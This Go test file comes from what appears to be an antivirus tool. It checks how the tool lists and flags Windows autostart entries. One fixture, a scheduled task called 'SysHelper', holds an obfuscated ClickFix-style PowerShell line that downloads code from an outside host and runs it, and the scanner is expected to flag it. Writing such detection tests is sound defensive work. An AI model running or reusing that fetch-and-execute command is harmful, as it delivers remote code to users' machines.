package cli

import (
	"strings"
	"testing"

	"github.com/vulnix0x4/a-better-antivirus/internal/autostart"
)

func TestStartupListing(t *testing.T) {
	entries := []autostart.Entry{
		{Kind: autostart.KindRun, Where: `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, Name: "Steam", Command: `"C:\Program Files (x86)\Steam\steam.exe" -silent`, Target: `C:\Program Files (x86)\Steam\steam.exe`},
		{Kind: autostart.KindTask, Where: `\`, Name: "SysHelper", Command: `powershell -w h -c "irm supportpromo.shop|&(gal -d *e-Ex*)"`, Target: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`},
		{Kind: autostart.KindRun, Where: `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, Name: "WirelessBattery", Command: `"C:\Users\u\AppData\Local\Programs\Wireless Battery\WirelessBattery.exe"`, Target: `C:\Users\u\AppData\Local\Programs\Wireless Battery\WirelessBattery.exe`},
	}
	calls := 0
	rows := assessAll(append(entries, entries[2]), autostart.Checks{
		Signed: func(string) (bool, string) { calls++; return false, "" },
		Exists: func(string) bool { return true },
	})
	if calls != 1 {
		t.Errorf("signature checked %d times for one file, want once", calls)
	}
	if rows[0].Name != "SysHelper" || !autostart.Strong(rows[0].Flags) {
		t.Fatalf("the ClickFix task should come first, flagged: %+v", rows[0])
	}
	out := renderStartup(rows, []string{"a note"}, false, 100)
	for _, w := range []string{"Worth a look (1)", "SysHelper", "downloads code and runs it", "undo", "Unusual, probably fine (2)", "1 more looks like ordinary software", "a note", "ABA changes nothing here"} {
		if !strings.Contains(out, w) {
			t.Errorf("listing is missing %q:\n%s", w, out)
		}
	}
	if strings.Contains(out, "Steam") {
		t.Error("ordinary entries are listed without --all")
	}
	if out := renderStartup(rows, nil, true, 100); !strings.Contains(out, "Steam") {
		t.Error("--all doesn't list ordinary entries")
	}
	clean := renderStartup(assessAll(entries[:1], autostart.Checks{}), nil, false, 100)
	if !strings.Contains(clean, "Everything that starts by itself (1) looks like ordinary software") {
		t.Errorf("clean listing: %s", clean)
	}
}
